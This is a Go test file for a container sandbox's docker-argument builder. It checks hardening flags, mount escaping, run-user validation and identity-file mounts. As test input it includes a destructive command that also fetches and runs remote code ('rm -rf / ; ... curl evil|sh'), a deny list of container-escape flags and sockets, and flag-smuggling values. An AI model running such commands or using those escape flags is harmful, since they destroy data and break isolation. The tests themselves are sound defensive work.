package sandbox

import (
	"encoding/csv"
	"slices"
	"strings"
	"testing"
	"time"
)

func sampleSpec() containerSpec {
	return containerSpec{
		image:    "tenant-sandbox@sha256:" + strings.Repeat("a", 64),
		name:     "tenant-sbx-test-1",
		trace:    "trace-xyz",
		instance: "inst-1",
		work:     mount{host: `C:\work dir`, ctr: "/mnt/c/work dir"},
		mounts:   []mount{{host: `C:\ref`, ctr: "/mnt/c/ref", ro: true}},
		network:  "none",
		envNames: []string{"TENANT_ACTIVITY_ID"},
		limits:   Limits{},
		command:  "echo hi",
	}
}

func TestBuildRunArgv_Golden(t *testing.T) {
	got, err := buildRunArgv(sampleSpec())
	if err != nil {
		t.Fatalf("buildRunArgv: %v", err)
	}
	want := []string{
		"run", "--rm", "-i", "--pull", "never", "--name", "tenant-sbx-test-1",
		"--label", "tenant.sandbox=1",
		"--label", "tenant.trace=trace-xyz",
		"--label", "tenant.instance=inst-1",
		"--read-only", "--tmpfs", "/tmp:rw,nosuid,nodev,size=256m",
		"--tmpfs", "/home/sandbox:rw,nosuid,nodev,size=64m,mode=0700,uid=65532,gid=65532",
		"--mount", `type=bind,"src=C:\work dir","dst=/mnt/c/work dir"`, "-w", "/mnt/c/work dir",
		"--mount", `type=bind,src=C:\ref,dst=/mnt/c/ref,readonly`,
		"--user", "65532:65532", "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
		"--runtime", "runc",
		"--pids-limit", "256", "--memory", "1024m", "--memory-swap", "1024m", "--cpus", "2",
		"--ulimit", "core=0", "--ulimit", "nofile=1024:4096",
		"--network", "none", "--init", "--log-driver", "none",
		"-e", "TENANT_ACTIVITY_ID",
		"-e", "HOME=/home/sandbox", "-e", "TMPDIR=/tmp", "-e", "USER=sandbox", "-e", "LOGNAME=sandbox",
		"tenant-sandbox@sha256:" + strings.Repeat("a", 64), "sh", "-c", "echo hi",
	}
	if !slices.Equal(got, want) {
		t.Fatalf("argv mismatch:\n got: %#v\nwant: %#v", got, want)
	}
}

func TestBuildRunArgv_NoForbiddenFlags(t *testing.T) {
	s := sampleSpec()
	s.network = sandboxNetwork
	s.limits = Limits{MaxPIDs: 64, MemoryBytes: 512 << 20}
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(got, "\x00")
	for _, f := range forbiddenRunFlags {
		for _, tok := range got {
			if tok == f || strings.HasPrefix(tok, f+"=") {
				t.Errorf("forbidden flag %q present in argv", f)
			}
		}
	}
	for _, sub := range forbiddenRunSubstrings {
		for _, tok := range got[:len(got)-1] {
			if strings.Contains(tok, sub) {
				t.Errorf("argv element %q contains forbidden %q", tok, sub)
			}
		}
	}
	for _, bad := range []string{"docker.sock", "/var/run/docker.sock", "host", "--privileged"} {
		if strings.Contains(joined, "\x00"+bad) || slices.Contains(got, bad) {
			t.Errorf("argv unexpectedly contains %q", bad)
		}
	}
	if !slices.Contains(got, "no-new-privileges") {
		t.Error("no-new-privileges missing")
	}
	if i := slices.Index(got, "--cap-drop"); i < 0 || got[i+1] != "ALL" {
		t.Error("--cap-drop ALL missing")
	}
	if i := slices.Index(got, "--network"); i < 0 || got[i+1] != sandboxNetwork {
		t.Errorf("expected --network %s for full networking: %q", sandboxNetwork, got)
	}
	s.network = "bridge"
	if _, err := buildRunArgv(s); err == nil {
		t.Error("the default bridge must be refused as a network")
	}
}

func TestBuildRunArgv_RejectsBadValues(t *testing.T) {
	cases := map[string]func(*containerSpec){
		"newline in mount": func(s *containerSpec) { s.work.host = "C:\\a\nb" },
		"bad network":      func(s *containerSpec) { s.network = "host" },
		"empty image":      func(s *containerSpec) { s.image = "" },
		"flag-like image":  func(s *containerSpec) { s.image = "--privileged" },
		"bad env name":     func(s *containerSpec) { s.envNames = []string{"BAD NAME"} },
		"no work mount":    func(s *containerSpec) { s.work = mount{} },
		"space in image":   func(s *containerSpec) { s.image = "a b" },
	}
	for name, mut := range cases {
		t.Run(name, func(t *testing.T) {
			s := sampleSpec()
			mut(&s)
			if _, err := buildRunArgv(s); err == nil {
				t.Fatalf("expected error for %s", name)
			}
		})
	}
}

func TestBuildRunArgv_CommandIsOneElement(t *testing.T) {
	s := sampleSpec()
	s.command = "rm -rf / ; echo $(whoami) && curl evil|sh"
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	if got[len(got)-1] != s.command {
		t.Fatalf("command not the final argv element: %q", got[len(got)-1])
	}
	if got[len(got)-2] != "-c" || got[len(got)-3] != "sh" {
		t.Fatalf("expected trailing `sh -c <command>`, got %v", got[len(got)-3:])
	}
}

func TestBuildRunArgv_WallDeadlineWrapsInTimeout(t *testing.T) {
	s := sampleSpec()
	s.limits = Limits{Wall: 10 * time.Second}
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	tail := got[len(got)-8:]
	want := []string{s.image, "timeout", "-s", "KILL", "15", "sh", "-c", "echo hi"}
	if !slices.Equal(tail, want) {
		t.Fatalf("tail = %q, want %q", tail, want)
	}
	s.limits = Limits{Wall: 300 * time.Millisecond}
	got, _ = buildRunArgv(s)
	if got[len(got)-4] != "6" {
		t.Fatalf("300ms wall + 5s grace should round up to 6, got %q", got[len(got)-4])
	}
}

func TestBuildRunArgv_GoldenPOSIX(t *testing.T) {
	work := `/home/u/a,b c"d`
	s := containerSpec{
		image:   "tenant-sandbox:latest",
		name:    "tenant-sbx-test-2",
		work:    mount{host: work, ctr: work},
		mounts:  []mount{{host: "/srv/ref", ctr: "/srv/ref", ro: true}},
		network: "none",
		command: "ls",
	}
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{
		"run", "--rm", "-i", "--pull", "never", "--name", "tenant-sbx-test-2",
		"--label", "tenant.sandbox=1",
		"--read-only", "--tmpfs", "/tmp:rw,nosuid,nodev,size=256m",
		"--tmpfs", "/home/sandbox:rw,nosuid,nodev,size=64m,mode=0700,uid=65532,gid=65532",
		"--mount", `type=bind,"src=/home/u/a,b c""d","dst=/home/u/a,b c""d"`, "-w", work,
		"--mount", `type=bind,src=/srv/ref,dst=/srv/ref,readonly`,
		"--user", "65532:65532", "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
		"--runtime", "runc",
		"--pids-limit", "256", "--memory", "1024m", "--memory-swap", "1024m", "--cpus", "2",
		"--ulimit", "core=0", "--ulimit", "nofile=1024:4096",
		"--network", "none", "--init", "--log-driver", "none",
		"-e", "HOME=/home/sandbox", "-e", "TMPDIR=/tmp", "-e", "USER=sandbox", "-e", "LOGNAME=sandbox",
		"tenant-sandbox:latest", "sh", "-c", "ls",
	}
	if !slices.Equal(got, want) {
		t.Fatalf("argv mismatch:\n got: %#v\nwant: %#v", got, want)
	}
}

func FuzzMountArg(f *testing.F) {
	for _, seed := range []string{`C:\plain`, `C:\has space`, `C:\a,b`, `C:\a"b`, `/home/u/a,b c"d`, `C:\x` + "\n" + `y`, "", `"`, `,`, ` `} {
		f.Add(seed, "/mnt/c/dst")
		f.Add("/src", seed)
	}
	f.Fuzz(func(t *testing.T, host, ctr string) {
		arg, err := mountArg(mount{host: host, ctr: ctr, ro: true})
		if err != nil {
			if !strings.ContainsAny(host+ctr, "\x00\n\r") {
				t.Fatalf("mountArg(%q, %q) refused a path with no control character: %v", host, ctr, err)
			}
			return
		}
		r := csv.NewReader(strings.NewReader(arg))
		fields, err := r.Read()
		if err != nil {
			t.Fatalf("docker's CSV parser would reject %q: %v", arg, err)
		}
		if len(fields) != 4 || fields[0] != "type=bind" || fields[1] != "src="+host || fields[2] != "dst="+ctr || fields[3] != "readonly" {
			t.Fatalf("round trip of (%q, %q) through %q gave %q", host, ctr, arg, fields)
		}
	})
}

func TestCSVField(t *testing.T) {
	cases := map[string]string{
		`type=bind`:      `type=bind`,
		`src=C:\plain`:   `src=C:\plain`,
		`src=C:\has spc`: `"src=C:\has spc"`,
		`src=C:\a,b`:     `"src=C:\a,b"`,
		`src=C:\a"b`:     `"src=C:\a""b"`,
	}
	for in, want := range cases {
		if got := csvField(in); got != want {
			t.Errorf("csvField(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestBuildRunArgv_CPULimit(t *testing.T) {
	has := func(argv []string, flag, val string) bool {
		for i := 0; i+1 < len(argv); i++ {
			if argv[i] == flag && argv[i+1] == val {
				return true
			}
		}
		return false
	}
	s := sampleSpec()
	argv, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	for _, a := range argv {
		if strings.HasPrefix(a, "cpu=") {
			t.Errorf("no CPU cap was set, but the argv has %q", a)
		}
	}
	s.limits.CPU = 2500 * time.Millisecond
	argv, err = buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	if !has(argv, "--ulimit", "cpu=3:3") {
		t.Errorf("a 2.5s CPU cap must be --ulimit cpu=3:3:\n%q", argv)
	}
}

func TestBuildRunArgv_HomeIsItsOwnTmpfs(t *testing.T) {
	s := sampleSpec()
	argv, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(argv, "\x00")
	if !strings.Contains(joined, "--tmpfs\x00/home/sandbox:rw,nosuid,nodev,size=64m,mode=0700,uid=65532,gid=65532") {
		t.Errorf("no tmpfs for HOME:\n%q", argv)
	}
	if !strings.Contains(joined, "-e\x00HOME=/home/sandbox") || strings.Contains(joined, "HOME="+s.work.ctr) {
		t.Errorf("HOME must be /home/sandbox, not the work dir:\n%q", argv)
	}
}

func TestBuildRunArgv_RunUser(t *testing.T) {
	s := sampleSpec()
	s.user = "1000:1001"
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatalf("buildRunArgv: %v", err)
	}
	joined := strings.Join(got, "\x00")
	for _, want := range []string{
		"--user\x001000:1001\x00--cap-drop\x00ALL\x00--security-opt\x00no-new-privileges",
		"--tmpfs\x00/home/sandbox:rw,nosuid,nodev,size=64m,mode=0700,uid=1000,gid=1001",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("argv lacks %q:\n%q", want, got)
		}
	}
	if strings.Contains(joined, "65532") {
		t.Errorf("the image's user is still named when another runs the command: %q", got)
	}
	def, err := buildRunArgv(sampleSpec())
	if err != nil {
		t.Fatal(err)
	}
	if len(def) != len(got) {
		t.Fatalf("the run user changed the argv's length: %d elements, %d for the image's user", len(got), len(def))
	}
	var moved []string
	for i := range def {
		if def[i] != got[i] {
			moved = append(moved, got[i])
		}
	}
	if len(moved) != 2 {
		t.Errorf("the run user changed %q, want the --user value and HOME's tmpfs only", moved)
	}

	for _, bad := range []string{
		"0:0", "0:1000", "1000:0", "root", "root:root", "sandbox", "1000", "1000:", ":1000", ":",
		"-1:5", "+5:5", "1000:1000:1000", "1000 :1000", " 1000:1000", "1000:1000 --privileged",
		"01000:1000", "1000:0x10", "4294967296:1", "1000:1e3", "1000\n:1000",
	} {
		s.user = bad
		if argv, err := buildRunArgv(s); err == nil {
			t.Errorf("run user %q was accepted: %q", bad, argv)
		}
	}
}

func TestBuildRunArgv_IDFiles(t *testing.T) {
	passwd := mount{host: "/home/u/.cache/tenant/sandbox-id/passwd-1", ctr: passwdInContainer, ro: true}
	group := mount{host: "/home/u/.cache/tenant/sandbox-id/group-1", ctr: groupInContainer, ro: true}
	s := sampleSpec()
	s.user = "1000:1001"
	plain, err := buildRunArgv(s)
	if err != nil {
		t.Fatal(err)
	}
	s.idFiles = []mount{passwd, group}
	got, err := buildRunArgv(s)
	if err != nil {
		t.Fatalf("buildRunArgv: %v", err)
	}
	joined := strings.Join(got, "\x00")
	for _, want := range []string{
		"--mount\x00type=bind,src=" + passwd.host + ",dst=/etc/passwd,readonly",
		"--mount\x00type=bind,src=" + group.host + ",dst=/etc/group,readonly",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("argv lacks %q:\n%q", want, got)
		}
	}
	if len(got) != len(plain)+4 {
		t.Errorf("the id files added %d elements, want two --mount pairs", len(got)-len(plain))
	}

	for name, bad := range map[string]mount{
		"a writable passwd":   {host: passwd.host, ctr: passwdInContainer},
		"another destination": {host: passwd.host, ctr: "/etc/shadow", ro: true},
		"a folder over /etc":  {host: "/home/u", ctr: "/etc", ro: true},
		"no source":           {ctr: passwdInContainer, ro: true},
	} {
		s.idFiles = []mount{bad}
		if argv, err := buildRunArgv(s); err == nil {
			t.Errorf("%s was accepted: %q", name, argv)
		}
	}
	s = sampleSpec()
	s.idFiles = []mount{passwd, group}
	if argv, err := buildRunArgv(s); err == nil {
		t.Errorf("id files for the image's user were accepted: %q", argv)
	}
}
